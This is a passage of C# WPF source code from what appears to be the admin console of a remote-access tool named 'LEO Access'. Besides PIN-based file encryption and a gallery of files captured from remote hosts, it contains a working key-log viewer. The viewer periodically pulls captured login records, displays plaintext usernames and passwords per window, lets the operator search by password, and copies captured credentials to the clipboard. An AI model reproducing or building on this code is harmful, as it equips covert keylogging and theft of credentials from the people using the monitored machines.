            var showPinPanel = enabled || _fileEncryptionSetupPending;
            FileEncryptionToggle.IsChecked = showPinPanel;
            FileEncryptionPinPanel.Visibility = showPinPanel ? Visibility.Visible : Visibility.Collapsed;
            FileEncryptionCurrentPinPanel.Visibility = configured ? Visibility.Visible : Visibility.Collapsed;
            FileEncryptionNewPinLabel.Text = configured ? "New PIN" : "PIN";
            FileEncryptionSetPinButton.Content = configured ? "Change PIN" : "Set PIN";
            FileEncryptionUnlockFolderButton.Visibility = enabled ? Visibility.Visible : Visibility.Collapsed;
            FileEncryptionStatusText.Text = !showPinPanel
                ? "File encryption is off."
                : !configured
                    ? "Enter a four-digit PIN."
                    : enabled
                        ? unlocked
                            ? "File encryption is on. Files are unlocked for this session."
                            : "File encryption is on. Enter the current PIN to change it, or open Files to unlock them."
                        : "File encryption is off. Enter the current PIN to change it, or toggle it on.";
        }
        finally
        {
            _suppressFileEncryptionUi = false;
        }
    }

    private void FileEncryptionToggle_Changed(object sender, RoutedEventArgs e)
    {
        if (_suppressFileEncryptionUi)
            return;
        if (FileEncryptionToggle.IsChecked == true)
        {
            if (!_fileProtection.IsGlobalConfigured)
            {
                _fileEncryptionSetupPending = true;
                FileEncryptionStatusText.Text = "Enter a four-digit PIN.";
                SyncFileEncryptionUi();
                return;
            }
            if (!_fileProtection.IsGlobalEnabled)
            {
                // Legacy configured-but-disabled vaults require a fresh Set PIN,
                // matching the new turn-off -> turn-on flow.
                var cleared = _fileProtection.DisableGlobalEncryption(clearConfiguration: true);
                if (!cleared.Success)
                {
                    ShowInlineFeedback(FileEncryptionStatusText,
                        cleared.Error ?? "Could not reset the old PIN.", InlineFeedbackKind.Error);
                    SyncFileEncryptionUi();
                    return;
                }
                _fileEncryptionSetupPending = true;
                FileEncryptionStatusText.Text = "Enter a four-digit PIN.";
                SyncFileEncryptionUi();
                return;
            }
            var enabled = _fileProtection.EnableGlobalEncryption();
            if (!enabled.Success)
            {
                ShowInlineFeedback(FileEncryptionStatusText, enabled.Error ?? "Could not enable file encryption.", InlineFeedbackKind.Error);
                SyncFileEncryptionUi();
                return;
            }
            var protectedFiles = _galleryService.ProtectAllExistingFiles();
            var protectedKeylogs = _localKeylogs.ProtectAllExisting(_galleryService.AccountCode);
            FileEncryptionStatusText.Text =
                $"{enabled.Message} {protectedFiles.Message} {protectedKeylogs.Message}";
        }
        else
        {
            _fileEncryptionSetupPending = false;
            if (!_fileProtection.IsGlobalConfigured)
            {
                SyncFileEncryptionUi();
                return;
            }

            // Turning encryption off always requires the current PIN, even when this
            // session is already unlocked.
            var dialog = new PinPromptDialog(
                "Enter the current four-digit PIN to turn off File Encryption.")
            {
                Owner = this
            };
            if (dialog.ShowDialog() != true)
            {
                SyncFileEncryptionUi();
                return;
            }
            var verified = _fileProtection.UnlockGlobal(dialog.Pin);
            if (!verified.Success)
            {
                ShowInlineFeedback(FileEncryptionStatusText, verified.Error ?? "The current PIN is incorrect.", InlineFeedbackKind.Error);
                SyncFileEncryptionUi();
                return;
            }

            var decrypted = _galleryService.DecryptAllFiles();
            var decryptedKeylogs = _localKeylogs.DecryptAllExisting(_galleryService.AccountCode);
            if (decrypted.Failed + decryptedKeylogs.Failed > 0)
            {
                ShowInlineFeedback(FileEncryptionStatusText,
                    $"File encryption stays on because {decrypted.Failed + decryptedKeylogs.Failed} file(s) could not be decrypted.",
                    InlineFeedbackKind.Error);
                SyncFileEncryptionUi();
                return;
            }
            var disabled = _fileProtection.DisableGlobalEncryption(clearConfiguration: true);
            if (!disabled.Success)
            {
                ShowInlineFeedback(FileEncryptionStatusText,
                    disabled.Error ?? "Could not disable file encryption.", InlineFeedbackKind.Error);
                SyncFileEncryptionUi();
                return;
            }
            FileEncryptionCurrentPinBox.Clear();
            FileEncryptionPinBox.Clear();
            FileEncryptionStatusText.Text = disabled.Message;
        }
        SyncFileEncryptionUi();
        RefreshGallery();
    }

    private bool EnsureFilesUnlockedForDecryption()
    {
        if (_fileProtection.IsGlobalUnlocked)
            return true;
        var dialog = new PinPromptDialog(
            "Enter the four-digit PIN to unlock all saved files for external folder access.")
        {
            Owner = this
        };
        if (dialog.ShowDialog() != true)
            return false;
        var result = _fileProtection.UnlockGlobal(dialog.Pin);
        if (!result.Success)
        {
            ShowInlineFeedback(FileEncryptionStatusText, result.Error ?? "The PIN is incorrect.", InlineFeedbackKind.Error);
            return false;
        }
        SyncFileEncryptionUi();
        return true;
    }

    private void FileEncryptionSetPinButton_Click(object sender, RoutedEventArgs e)
    {
        var newPin = FileEncryptionPinBox.Password;
        if (newPin.Length != 4 || !newPin.All(char.IsAsciiDigit))
        {
            ShowInlineFeedback(FileEncryptionStatusText, "Enter exactly four digits for the new PIN.", InlineFeedbackKind.Error);
            return;
        }

        if (_fileProtection.IsGlobalConfigured)
        {
            var currentPin = FileEncryptionCurrentPinBox.Password;
            if (currentPin.Length != 4 || !currentPin.All(char.IsAsciiDigit))
            {
                ShowInlineFeedback(FileEncryptionStatusText, "Enter the current four-digit PIN first.", InlineFeedbackKind.Error);
                return;
            }
            var changed = _fileProtection.ChangeGlobalPin(currentPin, newPin);
            if (!changed.Success)
            {
                ShowInlineFeedback(FileEncryptionStatusText, changed.Error ?? "Could not change the PIN.", InlineFeedbackKind.Error);
                return;
            }
            FileEncryptionCurrentPinBox.Clear();
            FileEncryptionPinBox.Clear();
            SyncFileEncryptionUi();
            ShowInlineFeedback(FileEncryptionStatusText, changed.Message, InlineFeedbackKind.Success);
            return;
        }

        var result = _fileProtection.SetGlobalPin(newPin);
        FileEncryptionPinBox.Clear();
        if (!result.Success)
        {
            ShowInlineFeedback(FileEncryptionStatusText, result.Error ?? "Could not set the PIN.", InlineFeedbackKind.Error);
            return;
        }
        _fileEncryptionSetupPending = false;
        var protectedFiles = _galleryService.ProtectAllExistingFiles();
        var protectedKeylogs = _localKeylogs.ProtectAllExisting(_galleryService.AccountCode);
        SyncFileEncryptionUi();
        ShowInlineFeedback(FileEncryptionStatusText,
            $"{result.Message} {protectedFiles.Message} {protectedKeylogs.Message}", InlineFeedbackKind.Success);
        RefreshGallery();
    }

    private void FileEncryptionCancelButton_Click(object sender, RoutedEventArgs e)
    {
        FileEncryptionCurrentPinBox.Clear();
        FileEncryptionPinBox.Clear();
        if (!_fileProtection.IsGlobalConfigured)
        {
            _fileEncryptionSetupPending = false;
            FileEncryptionStatusText.Text = "File encryption is off.";
            SyncFileEncryptionUi();
            return;
        }

        FileEncryptionStatusText.Text = _fileProtection.IsGlobalEnabled
            ? "PIN entry cleared."
            : "File encryption is off.";
    }

    private void FileEncryptionUnlockFolderButton_Click(object sender, RoutedEventArgs e)
    {
        if (!_fileProtection.IsGlobalEnabled)
        {
            FileEncryptionStatusText.Text = "Enable File Encryption and set a PIN first.";
            return;
        }
        if (!EnsureFilesUnlockedForDecryption())
            return;
        var result = _galleryService.DecryptAllFiles();
        var keylogs = _localKeylogs.DecryptAllExisting(_galleryService.AccountCode);
        FileEncryptionStatusText.Text = $"{result.Message} {keylogs.Message}";
        FileEncryptionStatusText.Foreground = (Brush)FindResource(
            result.Failed + keylogs.Failed > 0 ? "DangerBrush" : "SuccessBrush");
        RefreshGallery();
    }

    private bool EnsureFilesUnlocked()
    {
        if (!_fileProtection.IsGlobalEnabled || _fileProtection.IsGlobalUnlocked)
            return true;
        var dialog = new PinPromptDialog("Files are encrypted. Enter the four-digit PIN to display them.") { Owner = this };
        if (dialog.ShowDialog() != true)
            return false;
        var result = _fileProtection.UnlockGlobal(dialog.Pin);
        if (!result.Success)
        {
            ShowTopNotification(result.Error ?? "The PIN is incorrect.", TopNotificationKind.Error);
            return false;
        }
        SyncFileEncryptionUi();
        return true;
    }

    private void GalleryFileProtectionButton_Click(object sender, RoutedEventArgs e)
    {
        Guid hostId = Guid.Empty;
        string? hostName = null;

        if (GalleryItemsList.SelectedItem is GalleryItem selectedItem)
        {
            hostId = selectedItem.HostId;
            hostName = selectedItem.HostName;
        }
        else if (!string.IsNullOrWhiteSpace(_galleryHostFilter))
        {
            hostId = _galleryHostFilterId ?? Guid.Empty;
            hostName = _galleryHostFilter;
        }
        else if (_activeRemoteHost is DeviceDto activeHost)
        {
            hostId = activeHost.Id;
            hostName = activeHost.DisplayName;
        }

        if (string.IsNullOrWhiteSpace(hostName))
        {
            GalleryStatusText.Text = "Select a Host or one of its gallery files before configuring Encrypt.";
            return;
        }

        var dialog = new FileProtectionDialog(_fileProtection, _galleryService, hostId, hostName, _localKeylogs)
        {
            Owner = this
        };
        dialog.ShowDialog();
        RefreshGallery();
        GalleryStatusText.Text = dialog.ResultMessage;
    }

    private void GalleryItemsList_MouseDoubleClick(object sender, System.Windows.Input.MouseButtonEventArgs e)
    {
        if (FindVisualParent<DataGridRow>(e.OriginalSource as DependencyObject) is null)
        {
            e.Handled = true;
            return;
        }
        if (GalleryItemsList.SelectedItem is not GalleryItem item)
            return;
        try
        {
            var path = _galleryService.PrepareForOpen(item);
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(path) { UseShellExecute = true });
        }
        catch (Exception ex)
        {
            GalleryStatusText.Text = $"Could not open '{item.FileName}': {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}";
        }
    }

    private void GalleryItemsList_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        var selected = GalleryItemsList.SelectedItems.OfType<GalleryItem>().ToList();
        GallerySelectionText.Text = selected.Count switch
        {
            0 => "Select one or more gallery files to delete.",
            1 => $"Selected: {selected[0].FileName}  ·  Host: {selected[0].HostName}",
            _ => $"{selected.Count} files selected."
        };
        GalleryDeleteButton.IsEnabled = _sessionClient.IsSignedIn && selected.Count > 0;
        GalleryRenameButton.IsEnabled = _sessionClient.IsSignedIn && selected.Count == 1;
        GalleryDeleteButton.Content = selected.Count > 1 ? $"Delete Selected ({selected.Count})" : "Delete File";
        UpdateGalleryOpenFolderButtonState();
    }

    private void GalleryRenameButton_Click(object sender, RoutedEventArgs e)
    {
        if (!_sessionClient.IsSignedIn)
        {
            GalleryStatusText.Text = "Sign in before renaming a gallery file.";
            return;
        }
        if (GalleryItemsList.SelectedItem is not GalleryItem item)
        {
            GalleryStatusText.Text = "Select a gallery file to rename.";
            return;
        }

        var prompt = new TextPromptDialog(
            "Rename File",
            "Enter a new name. The original file extension is preserved automatically.",
            "File name",
            defaultValue: Path.GetFileNameWithoutExtension(item.FileName))
        {
            Owner = this
        };
        if (prompt.ShowDialog() != true)
            return;

        var result = _galleryService.Rename(item.FilePath, prompt.Value);
        GalleryStatusText.Text = result.Error ?? $"Renamed '{item.FileName}'.";
        RefreshGallery(preferredGalleryPath: result.RenamedPath);
    }

    private void GalleryDeleteButton_Click(object sender, RoutedEventArgs e)
    {
        if (!_sessionClient.IsSignedIn)
        {
            GalleryStatusText.Text = "Sign in before deleting a gallery file.";
            return;
        }

        var items = GalleryItemsList.SelectedItems.OfType<GalleryItem>().ToList();
        if (items.Count == 0)
        {
            GalleryStatusText.Text = "Select one or more gallery files to delete.";
            return;
        }

        var preview = items.Count == 1
            ? $"File: {items[0].FileName}\nHost: {items[0].HostName}\nCaptured: {items[0].DisplayDate} {items[0].DisplayTime}"
            : string.Join("\n", items.Take(8).Select(i => $"{i.FileName} — {i.HostName}")) +
              (items.Count > 8 ? $"\n...and {items.Count - 8} more" : string.Empty);
        var confirmed = ConfirmDeleteDialog.Show(
            this,
            items.Count == 1 ? "Delete Gallery File" : "Delete Selected Gallery Files",
            items.Count == 1
                ? "This permanently deletes the selected file from LEO Access and removes it from its storage folder. This action cannot be undone."
                : $"This permanently deletes {items.Count} selected files from LEO Access and removes them from their storage folders. This action cannot be undone.",
            preview);

        if (!confirmed)
            return;

        var failures = new List<string>();
        foreach (var item in items)
        {
            var result = _galleryService.Delete(item.FilePath);
            if (!result.Success)
                failures.Add(result.Error ?? item.FileName);
        }

        GalleryStatusText.Text = failures.Count == 0
            ? $"Deleted {items.Count} file(s) permanently from storage."
            : $"Deleted {items.Count - failures.Count} file(s); {failures.Count} failed: {string.Join("; ", failures.Take(3))}";
        RefreshGallery();
    }

    private sealed record FilesHostChoice(Guid? HostId, string? HostName, string DisplayName);
    private bool _suppressFilesHostFilterEvents;
    private long _lastDisplayedStatusBannerSequence;

    private void HandleDeviceNameChanged(Guid deviceId, string oldName, string newName)
    {
        try
        {
            _galleryService.RenameHost(deviceId, newName);
        }
        catch
        {
            // Best-effort cache rename; the next capture writes the canonical name.
        }

        for (var i = 0; i < _allKeylogRows.Count; i++)
        {
            if (_allKeylogRows[i].HostDeviceId == deviceId)
                _allKeylogRows[i] = _allKeylogRows[i] with { Host = newName };
        }

        if (_galleryHostFilterId == deviceId)
            _galleryHostFilter = newName;
        if (_keylogHostFilterId == deviceId)
            _keylogHostFilter = newName;

        if (_activeRemoteHost?.Id == deviceId)
        {
            _activeRemoteHost = _activeRemoteHost with { DisplayName = newName };
            _activeHostDisplayName = newName;
        }

        RefreshFilesHostDropdown();
        RefreshGallery();
        ApplyKeylogFilter();
        SynchronizeRemoteHostChoices();
    }

    private void HandleDeletedHostCaches(Guid deviceId)
    {
        if (_galleryHostFilterId == deviceId)
        {
            _galleryHostFilterId = null;
            _galleryHostFilter = null;
        }
        if (_keylogHostFilterId == deviceId)
        {
            _keylogHostFilterId = null;
            _keylogHostFilter = null;
        }

        _allKeylogRows.RemoveAll(row => row.HostDeviceId == deviceId);
        try
        {
            LocalHostStorage.DeleteHostFolders(_galleryService.AccountCode, deviceId, string.Empty);
        }
        catch
        {
            // Local storage cleanup is best-effort; the dropdown filter is authoritative.
        }

        RefreshFilesHostDropdown();
        RefreshGallery();
        ApplyKeylogFilter();
    }

    private void RefreshFilesHostDropdown(Guid? preferredHostId = null, string? preferredHostName = null)
    {
        if (FilesHostFilterCombo is null)
            return;

        var targetId = preferredHostId ?? _galleryHostFilterId ?? _keylogHostFilterId;
        var targetName = preferredHostName ?? _galleryHostFilter ?? _keylogHostFilter;

        var choices = new List<FilesHostChoice>
        {
            new(null, null, "All Hosts")
        };

        var seenIds = new HashSet<Guid>();
        var seenNames = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
        var activeDeviceIds = _adminVm.AllDevices
            .Where(d => !d.IsRevoked && d.Status != DeviceStatus.Revoked)
            .Select(d => d.Id)
            .ToHashSet();
        var localName = _testHostManager.TestComputerName;
        string NormalizeHostName(string name) =>
            IsLocalHostLabel(name) ? localName : name;
        bool IsLocalHostLabel(string name) =>
            name.Contains("TEST HOST", StringComparison.OrdinalIgnoreCase)
            || name.Contains("LOOPBACK", StringComparison.OrdinalIgnoreCase)
            || string.Equals(name, Environment.MachineName, StringComparison.OrdinalIgnoreCase)
            || name.Contains(Environment.MachineName, StringComparison.OrdinalIgnoreCase);

        void AddChoice(Guid hostId, string hostName)
        {
            if (string.IsNullOrWhiteSpace(hostName)
                || string.Equals(hostName, "Unknown Host", StringComparison.OrdinalIgnoreCase))
            {
                return;
            }

            var canonical = _hostIdentities.Resolve(hostId, hostName);
            var id = canonical.HostId != Guid.Empty ? canonical.HostId : hostId;
            var name = NormalizeHostName(
                string.IsNullOrWhiteSpace(canonical.HostName) ? hostName : canonical.HostName);

            if (id != Guid.Empty && !seenIds.Add(id))
                return;
            if (!seenNames.Add(name))
                return;

            choices.Add(new FilesHostChoice(id == Guid.Empty ? null : id, name, name));
        }

        foreach (var device in _adminVm.AllDevices
            .Where(d => !d.IsRevoked && d.Status != DeviceStatus.Revoked && d.IsApproved && !IsThisMachine(d))
            .OrderBy(d => d.DisplayName, StringComparer.OrdinalIgnoreCase))
        {
            AddChoice(device.Id, device.DisplayName);
        }

        try
        {
            foreach (var identity in _galleryService.ListHostIdentities())
            {
                var canonical = _hostIdentities.Resolve(identity.HostId, identity.HostName);
                // A deleted Host must never reappear from stale on-disk gallery records.
                if (canonical.HostId != Guid.Empty && !activeDeviceIds.Contains(canonical.HostId)
                    && !activeDeviceIds.Contains(identity.HostId))
                {
                    continue;
                }

                AddChoice(identity.HostId, identity.HostName);
            }
        }
        catch
        {
            // Ignore local gallery enumeration failures when building dropdown choices.
        }

        foreach (var row in _allKeylogRows)
        {
            var canonical = _hostIdentities.Resolve(row.HostDeviceId, row.DisplayHost);
            if (!string.IsNullOrWhiteSpace(row.DisplayHost)
                && canonical.HostId != Guid.Empty
                && !activeDeviceIds.Contains(canonical.HostId)
                && !activeDeviceIds.Contains(row.HostDeviceId))
            {
                continue;
            }

            AddChoice(row.HostDeviceId, row.DisplayHost);
        }

        if (!seenNames.Contains(localName))
            choices.Add(new FilesHostChoice(null, localName, localName));

        FilesHostChoice selected = choices[0];
        if (targetId is Guid tid && tid != Guid.Empty)
        {
            selected = choices.FirstOrDefault(c => c.HostId == tid)
                ?? (!string.IsNullOrWhiteSpace(targetName)
                    ? choices.FirstOrDefault(c => string.Equals(c.HostName, targetName, StringComparison.OrdinalIgnoreCase))
                    : null)
                ?? choices[0];
        }
        else if (!string.IsNullOrWhiteSpace(targetName))
        {
            selected = choices.FirstOrDefault(c => string.Equals(c.HostName, targetName, StringComparison.OrdinalIgnoreCase))
                ?? choices[0];
        }

        _suppressFilesHostFilterEvents = true;
        try
        {
            FilesHostFilterCombo.ItemsSource = choices;
            FilesHostFilterCombo.SelectedItem = selected;
        }
        finally
        {
            _suppressFilesHostFilterEvents = false;
        }
    }

    private void FilesHostFilterCombo_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (_suppressFilesHostFilterEvents || FilesHostFilterCombo?.SelectedItem is not FilesHostChoice choice)
            return;

        _galleryHostFilterId = choice.HostId;
        _galleryHostFilter = choice.HostName;
        _keylogHostFilterId = choice.HostId;
        _keylogHostFilter = choice.HostName;

        if (KeylogsSectionPanel?.Visibility == Visibility.Visible)
            ApplyKeylogFilter();
        else
            RefreshGallery();
    }

    private void FilesGalleryTabButton_Click(object sender, RoutedEventArgs e) =>
        ShowFilesSection(showKeylogs: false, preserveCurrentHostFilter: true);

    private void FilesKeylogsTabButton_Click(object sender, RoutedEventArgs e) =>
        ShowFilesSection(showKeylogs: true, preserveCurrentHostFilter: true);

    private void ShowFilesSection(bool showKeylogs, DeviceDto? preferredHost = null, bool preserveCurrentHostFilter = false)
    {
        if (FilesView is null)
            return;
        if (!EnsureFilesUnlocked())
            return;
        FilesView.Visibility = Visibility.Visible;
        GallerySectionPanel.Visibility = showKeylogs ? Visibility.Collapsed : Visibility.Visible;
        KeylogsSectionPanel.Visibility = showKeylogs ? Visibility.Visible : Visibility.Collapsed;
        FilesGalleryTabButton.Style = (Style)FindResource(showKeylogs ? "SecondaryButtonStyle" : "PrimaryButtonStyle");
        FilesKeylogsTabButton.Style = (Style)FindResource(showKeylogs ? "PrimaryButtonStyle" : "SecondaryButtonStyle");
        if (showKeylogs)
            StartKeylogRefreshTimer();
        else
            _keylogRefreshTimer?.Stop();

        if (preferredHost is not null)
        {
            var canonical = _hostIdentities.Resolve(preferredHost.Id, preferredHost.DisplayName);
            _galleryHostFilter = canonical.HostName;
            _galleryHostFilterId = canonical.HostId != Guid.Empty ? canonical.HostId : preferredHost.Id;
            _keylogHostFilter = canonical.HostName;
            _keylogHostFilterId = _galleryHostFilterId;
        }
        else if (!preserveCurrentHostFilter)
        {
            _galleryHostFilter = null;
            _galleryHostFilterId = null;
            _keylogHostFilter = null;
            _keylogHostFilterId = null;
        }

        RefreshFilesHostDropdown(_galleryHostFilterId, _galleryHostFilter);

        if (showKeylogs)
        {
            if (KeylogsSearchBox is not null)
                KeylogsSearchBox.Text = string.Empty;
            _ = LoadKeylogsAsync();
        }
        else
        {
            if (GallerySearchBox is not null)
                GallerySearchBox.Text = string.Empty;
            RefreshGallery();
        }
    }

    private void StartKeylogRefreshTimer()
    {
        if (_keylogRefreshTimer is null)
        {
            _keylogRefreshTimer = new DispatcherTimer
            {
                Interval = TimeSpan.FromSeconds(12)
            };
            _keylogRefreshTimer.Tick += (_, _) =>
            {
                if (!_sessionClient.IsSignedIn
                    || FilesView?.Visibility != Visibility.Visible
                    || KeylogsSectionPanel?.Visibility != Visibility.Visible)
                {
                    _keylogRefreshTimer?.Stop();
                    return;
                }

                _ = LoadKeylogsAsync();
            };
        }

        _keylogRefreshTimer.Start();
    }

    private List<LoginActivityRow> _allKeylogRows = new();
    private readonly List<LoginActivityRow> _contextMenuKeylogRows = new();

    private void KeylogsSearchBox_TextChanged(object sender, TextChangedEventArgs e) => ApplyKeylogFilter();

    private void ApplyKeylogFilter()
    {
        var term = KeylogsSearchBox?.Text?.Trim();
        List<LoginActivityRow> scoped;
        if (_keylogHostFilterId is Guid hostFilterId)
        {
            var ids = _hostIdentities.GetAliasIds(hostFilterId).ToHashSet();
            var names = _hostIdentities
                .GetAliasNames(hostFilterId, _keylogHostFilter)
                .ToHashSet(StringComparer.OrdinalIgnoreCase);
            scoped = _allKeylogRows
                .Where(row => ids.Contains(row.HostDeviceId) || names.Contains(row.DisplayHost))
                .ToList();
        }
        else if (_keylogHostFilter is not null)
        {
            var names = _hostIdentities
                .GetAliasNames(Guid.Empty, _keylogHostFilter)
                .ToHashSet(StringComparer.OrdinalIgnoreCase);
            scoped = _allKeylogRows
                .Where(row => names.Contains(row.DisplayHost))
                .ToList();
        }
        else
        {
            scoped = _allKeylogRows;
        }

        var rows = string.IsNullOrWhiteSpace(term)
            ? scoped
            : scoped.Where(row =>
                row.DisplayHost.Contains(term, StringComparison.OrdinalIgnoreCase)
                || row.Window.Contains(term, StringComparison.OrdinalIgnoreCase)
                || row.Username.Contains(term, StringComparison.OrdinalIgnoreCase)
                || row.Password.Contains(term, StringComparison.OrdinalIgnoreCase)).ToList();
        KeylogGrid.ItemsSource = rows;
        KeylogsStatusText.Text = rows.Count == 0
            ? _keylogHostFilter is null
                ? "No key-log records match the current search."
                : $"No key-log records for {_keylogHostFilter}."
            : $"{rows.Count} key-log record(s) for {_keylogHostFilter ?? "all authorised Hosts"}, newest first.";
        DeleteLoginEventsButton.IsEnabled = false;
        LoginActivitySelectionText.Text = "Select one or more key-log records to delete.";
    }

    private void KeylogsRefreshButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => KeylogsRefreshButton_ClickCoreAsync(sender, e), "KeylogsRefreshButton_Click");

    private async Task KeylogsRefreshButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        await LoadKeylogsAsync();
        RefreshFilesHostDropdown();
        KeylogGrid?.UnselectAll();
        if (LoginActivitySelectionText is not null)
            LoginActivitySelectionText.Text = "Select one or more key-log records to delete.";
        if (DeleteLoginEventsButton is not null)
            DeleteLoginEventsButton.IsEnabled = false;
        SetActivityStatus("Refreshed key log records.");
    }

    private async Task LoadKeylogsAsync()
    {
        if (_loadingKeylogs || !_sessionClient.IsSignedIn)
            return;

        _loadingKeylogs = true;
        try
        {
            KeylogsStatusText.Text = "Loading key-log records...";
            var entries = await _sessionClient.GetAllKeylogsAsync();
            _allKeylogRows = entries
                .Select(LoginActivityRow.TryCreate)
                .Where(row => row is not null)
                .Select(row => row!)
                .Select(row =>
                {
                    var canonical = _hostIdentities.Resolve(row.HostDeviceId, row.Host);
                    return row with
                    {
                        DisplayHost = canonical.HostName,
                        DisplayHostDeviceId = canonical.HostId
                    };
                })
                .OrderByDescending(row => row.At)
                .ToList();

            // Rewrite the local, per-Host text exports under the canonical Host so a rename
            // or re-enrolment cannot split one machine's keylogs into several folders.
            foreach (var group in _allKeylogRows.GroupBy(row => (row.DisplayHostDeviceId, row.DisplayHost)))
            {
                if (group.Key.DisplayHostDeviceId == Guid.Empty)
                    continue;
                _localKeylogs.WriteText(
                    _galleryService.AccountCode,
                    group.Key.DisplayHostDeviceId,
                    group.Key.DisplayHost,
                    group.Select(row => row with { Host = group.Key.DisplayHost }));
            }

            RefreshHostIdentityState();
            ApplyKeylogFilter();
            KeylogsStatusText.Text = _allKeylogRows.Count == 0
                ? "No key-log records have been uploaded yet. Records captured while the Host was offline are sent automatically when it reconnects."
                : $"{_allKeylogRows.Count} key-log record(s). Records captured while the Host was offline are sent automatically when it reconnects.";
        }
        catch (Exception ex)
        {
            // Keep the last successful rows visible during a transient offline/network
            // error; clearing the grid made captured logins appear to have been lost.
            DeleteLoginEventsButton.IsEnabled = KeylogGrid.SelectedItems.Count > 0
                && _sessionClient.IsSignedIn;
            KeylogsStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
        }
        finally
        {
            _loadingKeylogs = false;
        }
    }

    private void KeylogGrid_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        var count = KeylogGrid.SelectedItems.Count;
        DeleteLoginEventsButton.IsEnabled = count > 0 && _sessionClient.IsSignedIn;
        LoginActivitySelectionText.Text = count switch
        {
            0 => "Select one or more key-log records to delete.",
            1 => "Key-log record selected.",
            _ => $"{count} key-log records selected."
        };
    }

    private void KeylogGrid_PreviewMouseRightButtonDown(object sender, MouseButtonEventArgs e)
    {
        var row = ItemsControl.ContainerFromElement(KeylogGrid, e.OriginalSource as DependencyObject) as DataGridRow;
        if (row is null)
        {
            KeylogGrid.UnselectAll();
            _contextMenuKeylogRows.Clear();
            return;
        }
        if (!row.IsSelected)
        {
            KeylogGrid.SelectedItems.Clear();
            row.IsSelected = true;
            KeylogGrid.CurrentItem = row.Item;
        }
    }

    private void KeylogGrid_ContextMenuOpening(object sender, ContextMenuEventArgs e)
    {
        _contextMenuKeylogRows.Clear();
        _contextMenuKeylogRows.AddRange(KeylogGrid.SelectedItems.OfType<LoginActivityRow>());
        if (_contextMenuKeylogRows.Count == 0)
            e.Handled = true;
    }

    private void CopyUsernameMenuItem_Click(object sender, RoutedEventArgs e) =>
        CopySelectedKeylogValue(row => row.Username, "username / email");

    private void CopyPasswordMenuItem_Click(object sender, RoutedEventArgs e) =>
        CopySelectedKeylogValue(row => row.Password, "password");

    private void CopySelectedKeylogValue(Func<LoginActivityRow, string> selector, string label)
    {
        var selected = _contextMenuKeylogRows.Count > 0
            ? _contextMenuKeylogRows
            : KeylogGrid.SelectedItems.OfType<LoginActivityRow>().ToList();
        if (selected.Count == 0)
        {
            KeylogsStatusText.Text = "Select a key-log record first.";
            return;
        }

        var values = selected
            .Select(selector)
            .Where(value => !string.IsNullOrEmpty(value))
            .ToList();
        if (values.Count == 0)
        {
            KeylogsStatusText.Text = $"The selected record has no captured {label}.";
            return;
        }

        if (ClipboardCopy.TrySetText(string.Join(Environment.NewLine, values), out var error))
        {
            KeylogsStatusText.Text = values.Count == 1
                ? $"Copied {label} to the clipboard."
                : $"Copied {label}s for {values.Count} records to the clipboard.";
        }
        else
        {
            KeylogsStatusText.Text = $"Clipboard copy failed: {error}";
        }
    }

    private void DeleteLoginEventsButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => DeleteLoginEventsButton_ClickCoreAsync(sender, e), "DeleteLoginEventsButton_Click");

    private async Task DeleteLoginEventsButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (!_sessionClient.IsSignedIn)
        {
            KeylogsStatusText.Text = "Sign in before deleting key-log records.";
            return;
        }

        var selected = KeylogGrid.SelectedItems
            .OfType<LoginActivityRow>()
            .Where(row => row.Id != Guid.Empty && row.HostDeviceId != Guid.Empty)
            .ToList();
        if (selected.Count == 0)
        {
            KeylogsStatusText.Text = "Select one or more key-log records to delete.";
            return;
        }

        var preview = string.Join("\n", selected.Take(8).Select(row => $"{row.Date} {row.Time} — {row.Window} — {row.Username}"));
        if (selected.Count > 8)
            preview += $"\n… and {selected.Count - 8} more.";

        var confirmed = ConfirmDeleteDialog.Show(
            this,
            "Delete Key-Log Records",
            $"Permanently delete {selected.Count} selected key-log record(s) from LEO Access? This cannot be undone.",
            preview);
        if (!confirmed)
            return;

        try
        {
            DeleteLoginEventsButton.IsEnabled = false;
            var deleted = 0;
            foreach (var group in selected.GroupBy(row =>
                         row.DisplayHostDeviceId != Guid.Empty
                             ? row.DisplayHostDeviceId
                             : row.HostDeviceId))
            {
                deleted += await _adminVm.DeleteLoginEventsAsync(
                    group.Key,
                    group.Select(row => row.Id).ToList());
            }
            KeylogsStatusText.Text = $"Permanently deleted {deleted} key-log record(s).";
            await LoadKeylogsAsync();
        }
        catch (Exception ex)
        {
            KeylogsStatusText.Text = $"Delete failed: {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}";
            DeleteLoginEventsButton.IsEnabled = KeylogGrid.SelectedItems.Count > 0;
        }
    }

    private void HostFilesGalleryButton_Click(object sender, RoutedEventArgs e)
    {
        if (DevicesList.SelectedItem is not DeviceDto host)
            return;
        NavigateToSection(AdminNavSection.Gallery);
        ShowFilesSection(showKeylogs: false, preferredHost: host);
    }

    private void HostFilesKeylogsButton_Click(object sender, RoutedEventArgs e)
    {
        if (DevicesList.SelectedItem is not DeviceDto host)
            return;
        NavigateToSection(AdminNavSection.Gallery);
        ShowFilesSection(showKeylogs: true, preferredHost: host);
        try
        {
            var (_, keylogs) = _galleryService.EnsureHostFolders(host.Id, host.DisplayName);
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(keylogs) { UseShellExecute = true });
        }
        catch
        {
            // The in-app keylog list remains available if Explorer cannot open.
        }
    }
    private void SaveServerSettingsButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => SaveServerSettingsButton_ClickCoreAsync(sender, e), "SaveServerSettingsButton_Click");

    private async Task SaveServerSettingsButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var raw = ServerUrlSettingsBox.Text.Trim();
        if (!Uri.TryCreate(raw, UriKind.Absolute, out var uri)
            || uri.Scheme != Uri.UriSchemeHttps
            || string.IsNullOrWhiteSpace(uri.Host))
        {
